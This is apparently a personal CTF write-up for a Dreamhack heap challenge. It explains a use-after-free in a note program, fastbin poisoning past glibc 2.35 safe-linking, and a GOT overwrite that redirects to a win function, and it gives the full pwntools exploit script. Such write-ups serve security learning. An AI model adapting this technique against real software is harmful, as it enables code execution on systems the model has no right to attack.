+++
date = '2026-05-25'
draft = false
title = 'Dreamhack note Writeup'
ShowToc = true
tags = ["Dreamhack", "pwn"]
+++


## Challenge overview
    
Classic note challenge 🗒️

---

This was a very interesting heap challenge (at least for me!). The glibc version here was 2.35.

## Identifying the vulnerabilities

We had these options:

```c
int menu()
{
  puts("1. create");
  puts("2. read");
  puts("3. update");
  puts("4. delete");
  return printf("> ");
}
```

The vulnerability here is a UAF. The program's using a `ptr` table to all the chunks, and `free` doesn't clear it out afterwards:

```c
unsigned __int64 free_chnk()
{
  unsigned int v1; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v2; // [rsp+8h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  printf("idx: ");
  __isoc99_scanf("%d", &v1);
  if ( v1 >= 0xA )
    exit(1);
  if ( !*((_QWORD *)&unk_4040B0 + 2 * (int)v1) )
    exit(1);
  free(*((void **)&unk_4040B0 + 2 * (int)v1));
  return v2 - __readfsqword(0x28u);
}
```

`show` shows (haha) the same problem, we can view freed chunks (heap leaks) because no checks are made. And `update` will allow us to overwrite data in freed chunks (the `fd`/`bk` pointers).

My first thought was a tcache dup, but the problem is that this version of glibc is too recent for that to work. And `calloc` (that's what's being used on create) doesn't even touch the tcache - it only cares about the fastbins.

So what we need to do then is find a way to poison the fastbins. We have 10 slots; Plenty. So we can reach the fastbins by filling up the tcache (for each size, there are only 7 slots).

```python
for i in range(0, 9):
    create(str(i).encode(), b"24", chr(0x41+i).encode()*0x18)
    
create(b"9", b"33", b"hii")
    
for i in range(0, 9):
    delete(str(i).encode())    
```

Then, the next two chunks we free are going to be placed in the fastbins. The reason I chose two is so that we can calloc from the fastbins twice, the second time being the evil one.

There are two more things that pose problems: first, the security measure, *safe-linking*. That means that the `fd` pointer of a chunk is actually the actual `fd` pointer xor-ed with the  `chunk_addr >> 12`. This affects the fastbins. 

So we need to leak that. Luckily for us, the 7th chunk (the fastbins chunks are 7, 8 freed in this order) holds exactly `chunk_addr >> 12` in its `fd`. We can just show it and process it.

The second problem is that fastbin corruption is detected if we don't have a valid size chunk. We can use the `ptr` table for this. If we allocate a chunk with `0x21` size, it's going to pop up in the `ptr` table as `size`, `address`. 

What's being checked by `calloc` is whether `fd_chunk + 8` is a valid size. If we place `ptr`'s `size` in there, it's going to allocate a new chunk, where this chunk's data will overwrite that `ptr` entry's heap address.

So on the next modify, it will overwrite whatever address we chose to send inside `ptr`. 

This is how it's going to look when overwritten with `puts_got`.

```bash
pwndbg> x/25gx 0x4040A8
0x4040a8:       0x0000000000000018      0x0000000028a382a0
0x4040b8:       0x0000000000000018      0x0000000000404140
0x4040c8:       0x0000000000000018      0x0000000028a383a0
0x4040d8:       0x0000000000000018      0x0000000028a38300
0x4040e8:       0x0000000000000018      0x0000000028a38320
0x4040f8:       0x0000000000000018      0x0000000028a38340
0x404108:       0x0000000000000018      0x0000000028a38360
0x404118:       0x0000000000000018      0x0000000028a38380
0x404128:       0x0000000000000018      0x0000000028a383a0
0x404138:       0x0000000000000021      0x0000000000404020
```

Then, we can leverage the `win` function and pop a shell.

![challenge-screenshot](flag.png#center)

## The exploit

```python
from pwn import *
elf =  ELF("./note_patched")
libc = ELF("./libc.so.6")

context.arch = 'amd64'
cyberedu = 'host8.dreamhack.games:15782'

ip, port = cyberedu.split(':')
port = int(port)


if args.REMOTE:
    p = remote(ip, port)
else:
    p = elf.process()
    
#win
#chunks ptr at 0x4040A8
#dont need libc leak, just need overwrite got...

win = 0x401256
#gdb.attach(p)

def create(idx, size, data):
    p.recvuntil(b"> ")
    p.sendline(b"1")
    
    p.recvuntil(b": ")
    p.sendline(idx)
    
    p.recvuntil(b": ")
    p.sendline(size)
    
    p.recvuntil(b": ")
    p.send(data)

def show(idx):
    p.recvuntil(b"> ")
    p.sendline(b"2")
    
    p.recvuntil(b": ")
    p.sendline(idx)

def delete(idx):
    p.recvuntil(b"> ")
    p.sendline(b"4")
    
    p.recvuntil(b": ")
    p.sendline(idx)
    

def update(idx, data):
    p.recvuntil(b"> ")
    p.sendline(b"3")

    p.recvuntil(b": ")
    p.sendline(idx)
    
    p.recvuntil(b": ")
    p.send(data)
    
 #am facut niste reseach sa zicem; calloc NU ia din tchache
#putem ajunge in fastbin doar dupa ce tchache e plin


for i in range(0, 9):
    create(str(i).encode(), b"24", chr(0x41+i).encode()*0x18)
    
create(b"9", b"33", b"hii")
    
for i in range(0, 9):
    delete(str(i).encode())    

#chunk nr 7, 8 ends in fastbin! nice! 8 is head tho
#next time creating a chunk, its calloc-ed from fastbin
#i made two so that we can malloc twice after

#why 0x41cf76 instead of puts got(?) lol
#OK - concept nou - deci safe linking
#practic daca noi scriem in fd 0xdeadbeef, locatia care o fie folosita de fastbins
#daca ptr = 0xaaaabbb, o sa fie 0xdeadbeef ^ 0xaaaa. pt ca e >> 12 adica primul byte jumate.
#primul fastbin head pare ca contine acest leakulet. (7)

puts = elf.got[b"puts"]
show(b"7")
p.recvuntil(b": ")
data = p.recvline().strip()
val = u64(data.ljust(8, b"\x00"))

print(hex(val))

#si acum noi trimitem fd ^ val ca sa facem bypass la security

#ii dam 0x404138 -0x8 ca sa aiba size valid. apoi practic, suprascriem loc din ptr la acel chonk

puts_pro = puts ^ val
ptr_fake = (0x404138 -0x8) ^ val

update(b"8", p64(ptr_fake) + b'\x00' * 0x10)

create(b"2", b"24", b"A"*0x18)
create(b"1", b"24", p64(puts))

update(b"9", p64(win))

#daca specificam 0x4040a8?
#atunci are valid size
#si scriem in ptr table lol
#doar ca acel chunk ar trebui sa fie 0x21.

p.interactive()
```

---

As always, the full code can be found on my GitHub 
**[here](https://github.com/irinasusca/ctf-writeups/blob/main/dreamhack/note.py)**.
